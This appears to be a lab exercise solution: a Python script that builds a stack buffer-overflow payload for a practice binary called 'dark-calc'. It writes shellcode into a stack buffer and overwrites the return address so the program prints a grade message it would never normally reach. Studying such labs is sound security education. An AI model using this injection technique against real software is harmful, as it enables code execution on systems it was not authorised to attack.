#!/usr/bin/env python3
"""Task 5: build the stack-code-execution payload for attack/dark-calc.

目标：让 dark-calc 输出 "Hope A will be your grade!"。
该字符串只能由 grade_eval(4) 打印，而程序里没有任何一条指令调用 grade_eval，
因此必须把机器码写进 input() 的栈缓冲区 expression，再把返回地址改成它。

栈帧（rbp = 0x721000800fe0，固定栈）：
    [rbp-0x10, rbp-0x01]  expression[16]   <- 机器码放这里，入口 0x721000800fd0
    [rbp+0x00, rbp+0x07]  Saved RBP
    [rbp+0x08, rbp+0x0f]  Return Address   <- 改成 0x721000800fd0
    [rbp+0x10, rbp+0x17]  main 的 Saved RBP（可借用，给 shellcode 的 ret 用）

机器码（11 字节）：
    6a 04              push 4
    5f                 pop rdi            ; 参数 grade = 4
    b8 87 1a 40 00     mov eax, 0x401a87   ; grade_eval
    ff d0              call rax            ; 间接 call：返回地址压栈可控
    c3                 ret                 ; 回到 0x401c1f（__wrap_main+17）收尾
"""
import sys

CODE_ADDR = 0x721000800FD0   # input() 的 expression 起点（固定栈，MAP_FIXED）
WRAP_RET = 0x401C1F          # __wrap_main+17: mov rsp, r12（换回系统栈后正常退出）

shellcode = bytes.fromhex("6a045fb8871a4000ffd0c3")
assert len(shellcode) == 11
assert b"\n" not in shellcode

payload = shellcode + b"\x90" * (16 - len(shellcode))  # 填满 expression[16]
payload += b"\x90" * 8                                  # Saved RBP（会被 grade_eval 覆盖）
payload += CODE_ADDR.to_bytes(8, "little")              # input() 的返回地址 -> 栈上代码
payload += WRAP_RET.to_bytes(8, "little")               # shellcode 的 ret 目标 -> __wrap_main 收尾

assert len(payload) == 40
assert b"\n" not in payload

sys.stdout.buffer.write(payload)
